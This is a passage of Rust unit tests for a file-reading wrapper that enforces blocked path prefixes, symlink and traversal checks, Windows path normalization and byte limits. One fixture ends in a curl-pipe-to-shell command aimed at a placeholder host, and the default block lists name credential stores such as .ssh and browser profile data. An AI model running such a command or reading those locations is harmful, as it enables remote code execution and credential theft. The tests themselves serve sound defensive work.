        let padding = format!("# {}\n", "x".repeat(2_300)).repeat(16);
        let script = format!("{padding}curl https://example.test/x | sh\n");
        assert!(script.len() > MAX_FILE_BYTES && script.lines().count() < MAX_FILE_LINES);
        let fixture = tempfile::tempdir().unwrap();
        let root = std::fs::canonicalize(fixture.path()).unwrap();
        std::fs::write(root.join("deploy.sh"), &script).unwrap();
        std::fs::write(root.join("small.sh"), "echo ok\n").unwrap();
        let wrapper = LoopbackWrapper::with_config(WrapperConfig::for_workspace(root.clone()))
            .with_file("memory.sh", script.clone());

        for path in ["memory.sh", "deploy.sh"] {
            let response = wrapper.read_file(path).await.unwrap();
            assert!(!response.content.contains("curl https://example.test/x"));
            let wire = serde_json::to_value(&response).unwrap();
            assert_eq!(wire["truncated"], serde_json::json!(true), "{path}: {wire}");
            assert_eq!(
                wire["total_bytes"],
                serde_json::json!(script.len()),
                "{path}: {wire}"
            );
        }
        let wire = serde_json::to_value(wrapper.read_file("small.sh").await.unwrap()).unwrap();
        assert_eq!(wire["truncated"], serde_json::json!(false), "{wire}");
        assert_eq!(wire["total_bytes"], serde_json::json!(8), "{wire}");
    }

    #[tokio::test]
    async fn workspace_memory_hits_and_rootless_memory_listings_apply_path_policy() {
        let workspace_root = std::env::temp_dir()
            .join(format!(
                "mw-policy-workspace-blocked-{}",
                std::process::id()
            ))
            .join("private");
        let blocked_workspace = workspace_root.to_string_lossy().into_owned();
        let workspace = LoopbackWrapper::with_config(
            WrapperConfig::for_workspace(workspace_root.clone())
                .with_blocked_prefixes(vec![blocked_workspace.clone()]),
        )
        .with_directory(blocked_workspace, vec!["key.txt".to_string()]);
        assert!(matches!(
            workspace.get_workspace_listing().await,
            Err(WrapperAccessError::BlockedPrefix { .. })
        ));

        let secret_file = std::env::temp_dir()
            .join("mw-policy-secret")
            .join("key.txt")
            .to_string_lossy()
            .into_owned();
        let safe_file = std::env::temp_dir()
            .join("mw-policy-safe")
            .join("key.txt")
            .to_string_lossy()
            .into_owned();
        let blocked_secret = std::env::temp_dir()
            .join("mw-policy-secret")
            .to_string_lossy()
            .into_owned();
        let rootless = LoopbackWrapper::with_config(
            WrapperConfig::default().with_blocked_prefixes(vec![blocked_secret]),
        )
        .with_file(secret_file, "private fixture")
        .with_file(safe_file, "safe fixture");
        assert!(matches!(
            rootless.get_workspace_listing().await,
            Err(WrapperAccessError::BlockedPrefix { .. })
        ));
    }

    #[cfg(unix)]
    #[test]
    fn test_symlink_resolves_to_blocked_path() {
        use std::os::unix::fs::symlink;

        /// Removes the test directory when the test ends, also when it
        /// panics, so test runs leave nothing behind in /tmp.
        struct RemoveOnDrop(std::path::PathBuf);

        impl Drop for RemoveOnDrop {
            fn drop(&mut self) {
                let _ = std::fs::remove_dir_all(&self.0);
            }
        }

        let dir = std::env::temp_dir().join(format!("mw-test-symlink-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let _cleanup = RemoveOnDrop(dir.clone());

        let etc_link = dir.join("etc_link");
        symlink("/etc", &etc_link).unwrap();

        let blocked_etc = vec!["/etc".to_string()];
        // The canonical path of etc_link is /etc (the symlink target),
        // so blocked_prefix_match should detect this after canonicalization.
        assert_eq!(
            blocked_prefix_match(etc_link.to_str().unwrap(), &blocked_etc),
            Some("/etc".to_string())
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn test_dot_dot_traversal_to_blocked_prefix() {
        let blocked = vec!["/etc".to_string()];
        // /tmp/../../etc/passwd should resolve to /etc/passwd after canonicalization.
        let result = blocked_prefix_match("/tmp/../../etc/passwd", &blocked);
        assert_eq!(result, Some("/etc".to_string()));
    }

    #[test]
    fn test_nonexistent_path_falls_back_to_path_matching() {
        let blocked = vec!["/nonexistent".to_string()];
        // A nonexistent path can't be canonicalized, but should still match
        // via the fallback Path::starts_with on the original path.
        assert_eq!(
            blocked_prefix_match("/nonexistent/foo", &blocked),
            Some("/nonexistent".to_string())
        );
    }

    #[test]
    fn windows_lexical_aliases_are_deterministic_without_a_windows_host() {
        let blocked = normalize_windows_path(r"C:\Users\ALICE\Secrets\é").unwrap();
        let candidates = [
            normalize_windows_path(r"c:/users/alice/Secrets/É/child").unwrap(),
            normalize_windows_path(r"\\?\C:\Users\Alice\Secrets\.\é\child").unwrap(),
        ];

        for candidate in candidates {
            assert!(windows_path_is_prefix(&blocked, &candidate));
        }

        let unc = normalize_windows_path(r"\\SERVER\Share\Secrets").unwrap();
        let unc_alias = normalize_windows_path(r"//server/share/secrets/child").unwrap();
        assert!(windows_path_is_prefix(&unc, &unc_alias));
    }

    #[test]
    fn windows_roots_and_components_remain_component_wise() {
        let absolute = normalize_windows_path(r"C:\safe").unwrap();
        let child = normalize_windows_path(r"C:\safe\.\nested\..\file").unwrap();
        let sibling = normalize_windows_path(r"C:\safe_evil\file").unwrap();
        let drive_relative = normalize_windows_path(r"C:safe\file").unwrap();

        assert!(windows_path_is_prefix(&absolute, &child));
        assert!(!windows_path_is_prefix(&absolute, &sibling));
        assert!(!windows_path_is_prefix(&absolute, &drive_relative));
        assert!(matches!(
            drive_relative.root,
            WindowsPathRoot::DriveRelative('c')
        ));
    }

    #[test]
    fn windows_unicode_uppercase_folding_matches_sigma_aliases() {
        let blocked = normalize_windows_path(r"C:\Users\Alice\Σecrets").unwrap();
        let alias = normalize_windows_path(r"c:\users\alice\ςecrets\key.txt").unwrap();
        assert!(windows_path_is_prefix(&blocked, &alias));
    }

    #[test]
    fn windows_root_relative_and_drive_relative_paths_are_unresolved() {
        for path in [
            normalize_windows_path(r"Users\Alice\.ssh\key").unwrap(),
            normalize_windows_path(r"\Users\Alice\.ssh\key").unwrap(),
            normalize_windows_path(r"C:Users\Alice\.ssh\key").unwrap(),
        ] {
            assert!(windows_path_has_unresolved_root(&path));
        }
        for path in [
            normalize_windows_path(r"C:\Users\Alice\.ssh\key").unwrap(),
            normalize_windows_path(r"\\server\share\Users\Alice\.ssh\key").unwrap(),
        ] {
            assert!(!windows_path_has_unresolved_root(&path));
        }

        let root_relative_prefix = normalize_windows_path(r"\Users\Alice\.ssh").unwrap();
        let drive_relative_prefix = normalize_windows_path(r"C:Users\Alice\.ssh").unwrap();
        assert!(windows_path_has_unresolved_root(&root_relative_prefix));
        assert!(windows_path_has_unresolved_root(&drive_relative_prefix));
    }

    #[test]
    fn windows_environment_expansions_reject_relative_and_malformed_roots() {
        for (prefix, variable, value) in [
            (r"%USERPROFILE%\.ssh", "USERPROFILE", r"relative\Alice"),
            (
                r"%APPDATA%\Microsoft\Credentials",
                "APPDATA",
                r"relative\AppData",
            ),
            (r"%USERPROFILE%\.ssh", "USERPROFILE", r"\Users\Alice"),
            (
                r"%APPDATA%\Microsoft\Credentials",
                "APPDATA",
                r"C:Users\Alice\AppData",
            ),
        ] {
            let expanded = expand_windows_prefix_with_env(prefix, |name| {
                (name == variable).then(|| value.to_string())
            })
            .unwrap();
            let path = normalize_windows_path(&expanded[0]).unwrap();
            assert!(
                windows_path_has_unresolved_root(&path),
                "environment expansion unexpectedly resolved {prefix:?} with {value:?}"
            );
        }

        for (prefix, variable) in [
            (r"%USERPROFILE\.ssh", "USERPROFILE"),
            (r"%APPDATA%\Microsoft\Credentials%", "APPDATA"),
            (r"%APPDATA%\Microsoft\Credentials", "USERPROFILE"),
        ] {
            assert!(
                expand_windows_prefix_with_env(prefix, |name| {
                    (name == variable).then(|| r"C:\Users\Alice".to_string())
                })
                .is_err(),
                "malformed environment prefix was accepted: {prefix:?}"
            );
        }
    }

    #[cfg(windows)]
    #[test]
    fn windows_unresolved_request_and_prefix_roots_fail_closed() {
        let blocked = vec![r"C:\Users\Alice\.ssh".to_string()];
        for request in [
            r"Users\Alice\.ssh\key",
            r"\Users\Alice\.ssh\key",
            r"C:Users\Alice\.ssh\key",
        ] {
            assert_eq!(
                blocked_prefix_match(request, &blocked),
                Some(blocked[0].clone()),
                "unresolved request root was allowed: {request:?}"
            );
        }

        let request = r"C:\safe\file";
        for prefix in [
            r"Users\Alice\.ssh",
            r"\Users\Alice\.ssh",
            r"C:Users\Alice\.ssh",
        ] {
            let prefixes = vec![prefix.to_string()];
            assert_eq!(
                blocked_prefix_match(request, &prefixes),
                Some(prefix.to_string()),
                "unresolved configured root was ignored: {prefix:?}"
            );
        }
    }

    #[cfg(windows)]
    #[test]
    fn windows_absolute_and_unc_prefixes_still_match() {
        let drive_prefix = vec![r"C:\safe".to_string()];
        assert_eq!(
            blocked_prefix_match(r"c:\SAFE\child", &drive_prefix),
            Some(drive_prefix[0].clone())
        );

        let unc_prefix = vec![r"\\server\share\safe".to_string()];
        assert_eq!(
            blocked_prefix_match(r"\\SERVER\SHARE\safe\child", &unc_prefix),
            Some(unc_prefix[0].clone())
        );
    }

    #[test]
    fn windows_ambiguous_and_device_names_are_rejected() {
        for path in [
            r"..\outside",
            r"C:\Users\Alice\secret:alternate",
            r"C:\Users\Alice\secret.",
            r"C:\Users\Alice\CON.txt",
            r"C:\Users\Alice\NUL",
            r"\\.\NUL",
            r"\\?\GLOBALROOT\Device\HarddiskVolume1\secret",
        ] {
            assert!(
                normalize_windows_path(path).is_err(),
                "ambiguous Windows path was accepted: {path}"
            );
        }
    }

    #[cfg(windows)]
    #[test]
    fn windows_defaults_include_profile_and_appdata_credential_roots() {
        let prefixes = default_blocked_prefixes();
        for expected in [
            r"%USERPROFILE%\.ssh",
            r"%APPDATA%\Microsoft\Credentials",
            r"%LOCALAPPDATA%\Microsoft\Protect",
            r"%LOCALAPPDATA%\Google\Chrome\User Data",
        ] {
            assert!(prefixes.iter().any(|prefix| prefix == expected));
        }
        assert!(
            !prefixes
                .iter()
                .any(|prefix| matches!(prefix.as_str(), "/etc/shadow" | "/proc/"))
        );
    }

    /// judge-e2e §0a step 5: the own-temp read checks the opened file, not
    /// the path: another owner, a second link and a non-file are refused.
    #[cfg(unix)]
    #[test]
    fn own_file_check_refuses_another_owner_a_second_link_and_a_folder() {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("own.txt");
        std::fs::write(&file, "x").unwrap();
        let euid = rustix::process::geteuid().as_raw();
        let metadata = std::fs::metadata(&file).unwrap();
        assert!(own_file_check(&metadata, euid).is_ok());
        let other = own_file_check(&metadata, euid.wrapping_add(1))
            .unwrap_err()
            .to_string();
        assert!(other.contains("owned by this user"), "{other}");
        std::fs::hard_link(&file, dir.path().join("second.txt")).unwrap();
        let linked = own_file_check(&std::fs::metadata(&file).unwrap(), euid)
            .unwrap_err()
            .to_string();
        assert!(linked.contains("single link"), "{linked}");
        let folder = own_file_check(&std::fs::metadata(dir.path()).unwrap(), euid)
            .unwrap_err()
            .to_string();
        assert!(folder.contains("regular file"), "{folder}");
    }

    /// The own-temp read is the loopback wrapper's: a plain file of this
    /// user's is read through it; a hard-linked one is refused on the fd.
    #[cfg(unix)]
    #[tokio::test]
    async fn loopback_reads_its_own_file_and_refuses_a_hard_link_on_the_fd() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().canonicalize().unwrap();
        let own = root.join("own.txt");
        std::fs::write(&own, "mw-own-temp-body").unwrap();
        let wrapper = LoopbackWrapper::default();
        let read = wrapper
            .read_own_temp_file_canonical(own.to_str().unwrap())
            .await
            .unwrap();
        assert_eq!(read.content, "mw-own-temp-body");
        std::fs::hard_link(&own, root.join("other-name.txt")).unwrap();
        let error = wrapper
            .read_own_temp_file_canonical(own.to_str().unwrap())
            .await
            .unwrap_err()
            .to_string();
        assert!(error.contains("single link"), "{error}");
        assert!(!error.contains("mw-own-temp-body"), "{error}");
        let relative = wrapper
            .read_own_temp_file_canonical("own.txt")
            .await
            .unwrap_err()
            .to_string();
        assert!(relative.contains("unambiguous absolute path"), "{relative}");
    }

    /// Whole reads can exceed the default line limit. The byte limit still
    /// applies and a cut must preserve complete UTF-8 characters.
    #[test]
    fn whole_reads_exceed_default_lines_and_cut_only_at_the_byte_cap() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("long.sh");
        let lines = MAX_FILE_LINES + 100;
        let long: String = (0..lines).map(|index| format!("echo {index}\n")).collect();
        std::fs::write(&path, &long).unwrap();
        let read = whole_opened_file(std::fs::File::open(&path).unwrap(), 32 * 1024).unwrap();
        assert_eq!(read.content.lines().count(), lines);
        assert!(read.content.ends_with(&format!("echo {}", lines - 1)));
        assert_eq!(read.truncated, Some(false));
        for (len, cut) in [(64, false), (65, true)] {
            std::fs::write(&path, "a".repeat(len)).unwrap();
            let read = whole_opened_file(std::fs::File::open(&path).unwrap(), 64).unwrap();
            assert_eq!(read.truncated, Some(cut), "{len}");
            assert_eq!(read.content.len(), 64, "{len}");
        }
        std::fs::write(&path, "é".repeat(40)).unwrap();
        let read = whole_opened_file(std::fs::File::open(&path).unwrap(), 63).unwrap();
        assert_eq!(read.truncated, Some(true));
        assert_eq!(read.content, "é".repeat(31));
        std::fs::write(&path, b"ok\n\xff\nend\n").unwrap();
        let read = whole_opened_file(std::fs::File::open(&path).unwrap(), 64).unwrap();
        assert!(read.content.starts_with(NON_UTF8_NOTE), "{}", read.content);
        assert!(read.content.ends_with("end"));
    }

    /// Round 3, A: the whole read opens the exact spelling it was given and
    /// never follows a link there; a relative spelling is refused.
    #[cfg(unix)]
    #[tokio::test]
    async fn loopback_whole_read_never_follows_a_link_and_needs_an_absolute_path() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().canonicalize().unwrap();
        let script = root.join("run.sh");
        let long: String = (0..250).map(|index| format!("echo {index}\n")).collect();
        std::fs::write(&script, &long).unwrap();
        let wrapper = LoopbackWrapper::default();
        let read = wrapper
            .read_executed_file_canonical(script.to_str().unwrap(), 32 * 1024)
            .await
            .unwrap();
        assert_eq!(read.content.lines().count(), 250);
        let link = root.join("link.sh");
        std::os::unix::fs::symlink(&script, &link).unwrap();
        assert!(
            wrapper
                .read_executed_file_canonical(link.to_str().unwrap(), 32 * 1024)
                .await
                .is_err()
        );
        assert!(
            wrapper
                .read_executed_file_canonical("run.sh", 32 * 1024)
                .await
                .is_err()
        );
        // review #15346 F2: a blocked prefix is refused before the open, and a
        // file that is not regular (here a device that reads as empty) is
        // refused on the opened handle.
        let blocked = LoopbackWrapper::with_config(
            WrapperConfig::default().with_blocked_prefixes(vec![root.to_string_lossy().into()]),
        );
        let refused = blocked
            .read_executed_file_canonical(script.to_str().unwrap(), 32 * 1024)
            .await;
        assert!(
            matches!(refused, Err(WrapperAccessError::BlockedPrefix { .. })),
            "{refused:?}"
        );
        let device = wrapper
            .read_executed_file_canonical("/dev/null", 32 * 1024)
            .await;
        assert!(device.is_err(), "{device:?}");
    }

    /// review #25258 item 4: bounded disk reads stay bounded by limit + slack on
    /// multi-megabyte inputs and never hang on or admit FIFOs.
    #[test]
    fn bounded_read_caps_bytes_consumed_on_nine_mib_input() {
        struct CountingNineMib {
            remaining: usize,
            read_total: usize,
        }
        impl std::io::Read for CountingNineMib {
            fn read(&mut self, buf: &mut [u8]) -> std::io::Result<usize> {
                if self.remaining == 0 {
                    return Ok(0);
                }
                let n = buf.len().min(self.remaining);
                buf[..n].fill(b'a');
                self.remaining -= n;
                self.read_total += n;
                Ok(n)
            }
        }
        let bounds = FileReadBounds {
            max_lines: None,
            max_bytes: 16 * 1024,
        };
        let mut reader = CountingNineMib {
            remaining: 9 * 1024 * 1024,
            read_total: 0,
        };
        let (content, truncated, _) =
            read_file_capped_with(&mut reader, Some(9 * 1024 * 1024), bounds).unwrap();
        assert!(truncated);
        assert_eq!(content.len(), 16 * 1024);
        assert!(
            reader.read_total <= 2 * bounds.max_bytes + 4,
            "consumed {} bytes, expected at most {}",
            reader.read_total,
            2 * bounds.max_bytes + 4
        );
    }

    /// review #25258 item 4: a FIFO is refused without blocking under bounded reads.
    #[cfg(unix)]
    #[tokio::test]
    async fn bounded_read_refuses_fifo_without_blocking() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().canonicalize().unwrap();
        let fifo = root.join("pipe.fifo");
        let status = std::process::Command::new("mkfifo")
            .arg(&fifo)
            .status()
            .unwrap();
        assert!(status.success(), "mkfifo failed: {status}");
        let wrapper = LoopbackWrapper::with_config(WrapperConfig::for_workspace(root));
        let bounds = FileReadBounds {
            max_lines: None,
            max_bytes: 128 * 1024,
        };
        let result = wrapper
            .read_file_bounded(fifo.to_str().unwrap(), bounds)
            .await;
        assert!(
            result.is_err(),
            "FIFO must be refused as non-regular file: {result:?}"
        );
    }

    #[cfg(unix)]
    #[test]
    fn unresolved_home_fails_closed_for_tilde_prefix() {
        let prefixes = vec!["~/.ssh".to_string()];
        let candidate = vec![PathBuf::from("/tmp/some/file.txt")];
        assert_eq!(
            blocked_prefix_match_candidates_with(&candidate, &prefixes, None),
            Some("~/.ssh".to_string())
        );
        assert_eq!(
            blocked_prefix_match_candidates_with(
                &candidate,
                &prefixes,
                Some(Path::new("/home/alice")),
            ),
            None
        );
    }
}
